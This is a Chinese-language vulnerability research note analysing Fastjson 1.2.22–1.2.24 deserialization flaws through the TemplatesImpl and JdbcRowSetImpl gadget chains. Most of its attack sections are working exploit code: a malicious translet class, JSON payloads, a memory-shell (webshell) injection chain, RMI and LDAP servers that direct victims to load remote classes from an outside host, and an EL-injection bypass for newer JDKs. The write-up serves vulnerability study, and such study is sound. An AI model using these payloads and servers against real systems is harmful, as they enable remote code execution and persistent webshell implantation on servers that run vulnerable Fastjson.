---
title: "FastJson 1.2.24 漏洞分析"
slug: axcgyfb4zirlwiyo
doc_id: 264843997
category: "漏洞研究"
path: "漏洞研究 / 组件 / FastJason"
created: 2026-04-08 06:29
updated: 2026-04-13 00:34
words: 11745
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/axcgyfb4zirlwiyo
---
# 环境
+ <font style="color:rgb(80, 80, 92);">1.2.22 <= Fastjson <= 1.2.24</font>
+ <font style="color:rgb(80, 80, 92);">jdk8u66</font>

```java
<dependencies>
<dependency>
    <groupId>com.unboundid</groupId>
    <artifactId>unboundid-ldapsdk</artifactId>
    <version>4.0.9</version>
</dependency>
<dependency>
    <groupId>commons-io</groupId>
    <artifactId>commons-io</artifactId>
    <version>2.5</version>
</dependency>
<dependency>
    <groupId>com.alibaba</groupId>
    <artifactId>fastjson</artifactId>
    <version>1.2.24</version>
</dependency>
<dependency>
    <groupId>commons-codec</groupId>
    <artifactId>commons-codec</artifactId>
    <version>1.12</version>
</dependency>
</dependencies>
```

# 利用链分析
FastJson原生反序列化主要有两条利用链，<font style="color:rgb(80, 80, 92);background-color:rgb(247, 247, 247);">一条是基于 TemplatesImpl 的链子，另一条是基于 JdbcRowSetImpl 的链子。</font>

## <font style="color:rgb(80, 80, 92);background-color:rgb(247, 247, 247);">TemplatesImpl利用链</font>
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776039568759-acc65537-524a-4340-8e63-4dc3ce70ee9b.png)

通过上篇FastJson基础的学习，我们知道在反序列化的时候会去调用@type中赋值的类中的构造函数、getter和setter方法

所以我们需要去寻找这三个地方有问题的类

### 利用链分析
TemplatesImpl我们之前在学习cc3的时候遇到过，会通过TemplatesImpl去加载恶意字节码。我们在回头看一下cc3的漏洞触发点

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630323321-90e016e6-9d01-419a-b5a4-c53f9f04ba6f.png)

发现漏洞点其实就是一个getter方法，所以TemplatesImpl是满足我们FastJson反序列化的利用条件的

利用链分析这块我个人感觉是和cc3很像的，区别在于cc3中赋值参数是通过反射修改，而这里直接放到json字符串中就行



这里有三个属性需要赋值

**_name不能为null**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630552378-07fc6e58-150e-4f33-8a75-a53637e8a36b.png)

**_tfactory需要赋值为null**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630727184-6039d718-acc8-4b5e-87b4-9e9e200786e6.png)

**_bytecodes需要赋值为恶意字节码**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630811944-b061ab70-9c93-4be0-87da-107817f30b99.png)



当然，仅仅只给这三个值赋值是不行的

FastJson对自动调用的getter方式是有要求的

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630949476-bcd84025-8290-4cdb-a35b-eb2dedcf9f90.png)<font style="color:rgb(80, 80, 92);">这里我们想去调用的 </font>`<font style="color:rgb(83, 83, 96);">getTransletInstance()</font>`<font style="color:rgb(80, 80, 92);"> 这个方法不满足上述的返回值，它返回的是一个抽象类。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775630985755-7824ff1d-5300-4613-92eb-5f5ca2fd3179.png)

继续往上寻找，发现newTransformer()方法调用了getTransletInstance()方法，getOutputProperties方法调用了newTransformer方法

```java
getOutputProperties()  ---> newTransformer() ---> TransformerImpl(getTransletInstance(), _outputProperties,  
 _indentNumber, _tfactory);
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775631119795-c159542c-b626-4cad-8db8-484f9ee7d021.png)

这个方法也是个getter方法，并且返回值Properties也继承自Map类型

所以我们还需要给_outputProperties属性赋值

### EXP编写
分析完成后我们直接来写exp

反序列化的时候要记得加上<font style="color:rgb(80, 80, 92);">加上 </font>`<font style="color:rgb(83, 83, 96);">Object.class</font>`<font style="color:rgb(80, 80, 92);"> 与 </font>`<font style="color:rgb(83, 83, 96);">Feature.SupportNonPublicField</font>`<font style="color:rgb(80, 80, 92);">，因为 </font>`<font style="color:rgb(83, 83, 96);">getOutputProperties()</font>`<font style="color:rgb(80, 80, 92);"> 方法是私有的</font>

**<font style="color:rgb(80, 80, 92);">恶意命令执行类，记住要继承</font>**<font style="color:#080808;background-color:#ffffff;">AbstractTranslet类</font>

```java
package moon5.fun.chain1;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

import java.io.IOException;

public class Rce extends AbstractTranslet {

    public Rce() {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}

```

**EXP**

```java
package moon5.fun.chain1;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import java.io.IOException;
import java.util.Base64;

public class TemplatesImplExp {
    public static void main(String[] args) throws Exception {

        final String className = "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl";
        JavaClass rceClass = new ClassParser(Rce.class.getResourceAsStream("Rce.class"), "Rce").parse();
        //{"@type":"","_bytecodes":"",'_name':'moon','_tfactory':{},'_outputProperties':{}}
        String jsonPayload = "{" +
                "\"@type\":\"" + className +"\"," +
                "\"_bytecodes\":[\"" + Base64.getEncoder().encodeToString(rceClass.getBytes()) + "\"]," +
                "'_name':'moon'," +
                "'_tfactory':{}," +
                "'_outputProperties':{}" +
                "}";
        System.out.println(jsonPayload);
        JSON.parseObject(jsonPayload, Object.class, Feature.SupportNonPublicField);


    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775634501291-afbb673f-f607-441e-972e-67440f918626.png)



### 原生反序列化打内存马
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776040424755-eebdbc66-3a84-4991-962c-385a14042474.png)

**exp**

```java
    private static Object getMemory() throws Exception {
        TemplatesImpl templates = TemplatesImpl.class.newInstance();
        byte[] bytes = Files.readAllBytes(Paths.get("F:\\JavaLearing\\class\\IceShell.class"));
        setValue(templates, "_name", "1");
        setValue(templates, "_tfactory", null);
        setValue(templates, "_bytecodes", new byte[][]{bytes});

        JSONArray jsonArray = new JSONArray();
        jsonArray.add(templates);

        BadAttributeValueExpException bd = new BadAttributeValueExpException(null);
        setValue(bd, "val", jsonArray);

        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put(templates, bd);
        return hashMap;

    }
```

BadAttributeValueExpException类中的readObject方法会调用get方法获取val属性的值，并调用toString方法，也就是jsonArray.toString()

在Fastjson中，调用toString方法会自动调用所有getter方法去获取属性值，最终触发Fastjson TemplatesImpl原生反序列化

**gadget chain**

```java
BadAttributeValueExpException -> readObject()
        -> get(val) -> val: jsonArray
        -> jsonArray.toString()
            -> TemplateImpl.getoutputProperties()
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775966874222-f338abcc-a18c-45e0-a6ed-b6fc872d8941.png)



## JdbcRowSetImpl利用链
这条利用链也就是结合了我们常用的JNDI注入的方式

<font style="color:rgb(80, 80, 92);">基于 JdbcRowSetImpl 的利用链主要有两种利用方式，即 JNDI + RMI 和 JNDI + LDAP，都是属于基于 Bean Property 类型的 JNDI 的利用方式。</font>

<font style="color:rgb(80, 80, 92);"></font>

### <font style="color:rgb(80, 80, 92);">JNDI + RMI</font>
先去JdbcRowSetImpl类中查找一下有没有可以利用的setter和getter方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775635014675-2fc2eefc-90ec-42c2-9a71-3e9edaa57d89.png)

找到了setDataSourceName方法，这个方法是用来设置数据库源的

我们可以将这个属性赋值为我们的rmi服务地址，以此触发jndi 的Reference攻击



我们先起一个RMI server，然后将恶意类放在vps中

```java
package moon5.fun.chain2.rmi;

import javax.naming.InitialContext;
import javax.naming.Reference;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class RmiServer {
    public static void main(String[] args) throws Exception{
        InitialContext context = new InitialContext();
        Registry registry = LocateRegistry.createRegistry(1099);
        Reference ref = new Reference("Rce", "Rce", "http://211.154.17.178:1234/");
        context.rebind("rmi://127.0.0.1/remoteObj", ref);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775647270774-57097cce-80ad-4492-9058-5ca3e22cc59b.png)

**EXP**

```java
package moon5.fun.chain2;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;

public class JdbcRowSetImplExp {
    public static void main(String[] args) {
        //{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/remoteObj","autoCommit":true}
        String jsonPayload = "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"," +
                "\"dataSourceName\":\"rmi://127.0.0.1:1099/remoteObj\"," +
                "\"autoCommit\":true}";
        JSON.parseObject(jsonPayload, Object.class, Feature.SupportNonPublicField);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775647286403-13711ee9-0b32-4219-94c0-aa55a68ae839.png)

### JNDI + LDAP
原理就不分析了，和之前一样，直接上EXP

**Server**

```java
package moon5.fun.chain2.ldap;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPException;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;
import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;
import java.net.InetAddress;
import java.net.MalformedURLException;
import java.net.URL;


// jndi 绕过 jdk8u191 之前的攻击
public class JNDILdapServer {
    private static final String LDAP_BASE = "dc=example,dc=com";
    public static void main (String[] args) {
        String url = "http://x.x.x.x:1234/#Rce";
        int port = 1099;
        try {
            InMemoryDirectoryServerConfig config = new InMemoryDirectoryServerConfig(LDAP_BASE);
            config.setListenerConfigs(new InMemoryListenerConfig(
                    "listen",
                    InetAddress.getByName("0.0.0.0"),
                    port,
                    ServerSocketFactory.getDefault(),
                    SocketFactory.getDefault(),
                    (SSLSocketFactory) SSLSocketFactory.getDefault()));

            config.addInMemoryOperationInterceptor(new OperationInterceptor(new URL(url)));
            InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
            System.out.println("Listening on 0.0.0.0:" + port);
            ds.startListening();
        }
        catch ( Exception e ) {
            e.printStackTrace();
        }
    }
    private static class OperationInterceptor extends InMemoryOperationInterceptor {
        private URL codebase;
        /**
         * */ public OperationInterceptor ( URL cb ) {
            this.codebase = cb;
        }
        /**
         * {@inheritDoc}
         * * @see com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor#processSearchResult(com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult)
         */ @Override
        public void processSearchResult ( InMemoryInterceptedSearchResult result ) {
            String base = result.getRequest().getBaseDN();
            Entry e = new Entry(base);
            try {
                sendResult(result, base, e);
            }
            catch ( Exception e1 ) {
                e1.printStackTrace();
            }
        }
        protected void sendResult ( InMemoryInterceptedSearchResult result, String base, Entry e ) throws LDAPException, MalformedURLException {
            URL turl = new URL(this.codebase, this.codebase.getRef().replace('.', '/').concat(".class"));
            System.out.println("Send LDAP reference result for " + base + " redirecting to " + turl);
            e.addAttribute("javaClassName", "Exploit");
            String cbstring = this.codebase.toString();
            int refPos = cbstring.indexOf('#');
            if ( refPos > 0 ) {
                cbstring = cbstring.substring(0, refPos);
            }
            e.addAttribute("javaCodeBase", cbstring);
            e.addAttribute("objectClass", "javaNamingReference");
            e.addAttribute("javaFactory", this.codebase.getRef());
            result.sendSearchEntry(e);
            result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
        }

    }
}
```

**EXP**

```java
package moon5.fun.chain2.ldap;

import com.alibaba.fastjson.JSON;

public class JdbcRowSetImplLdapExp {
    public static void main(String[] args) {
        String payload = "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://localhost:1099/Exploit\", \"autoCommit\":true}";
        JSON.parse(payload);
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775647423507-fe35e546-f8c8-404f-aeae-36d14a3049f7.png)



### 高版本JDK绕过
和JNDI高版本JDK绕过是一样的，直接上EXP

**JNDI Server**

```java
package moon5.fun.chain2.highJDKBypass;

import com.sun.jndi.rmi.registry.ReferenceWrapper;
import org.apache.naming.ResourceRef;

import javax.naming.InitialContext;
import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class JndiServer {
    public static void main(String[] args) throws Exception{
        Registry registry = LocateRegistry.createRegistry(1099);
        InitialContext context = new InitialContext();

        ResourceRef ref = new ResourceRef("javax.el.ELProcessor",
                null, "", "", true,
                "org.apache.naming.factory.BeanFactory", null);
        ref.add(new StringRefAddr("forceString", "x=eval"));
        ref.add(new StringRefAddr("x", "Runtime.getRuntime().exec('calc')"));
        context.bind("rmi://127.0.0.1:1099/Object", ref);
    }
}

```

**EXP**

```java
package moon5.fun.chain2.highJDKBypass;

import com.alibaba.fastjson.JSON;

public class BypassExp {
    public static void main(String[] args) {
        String payload = "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://localhost:1099/Object\", \"autoCommit\":true}";
        JSON.parse(payload);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775648303768-4ceb48bb-80ae-4b2a-8b39-fd54a894192b.png)
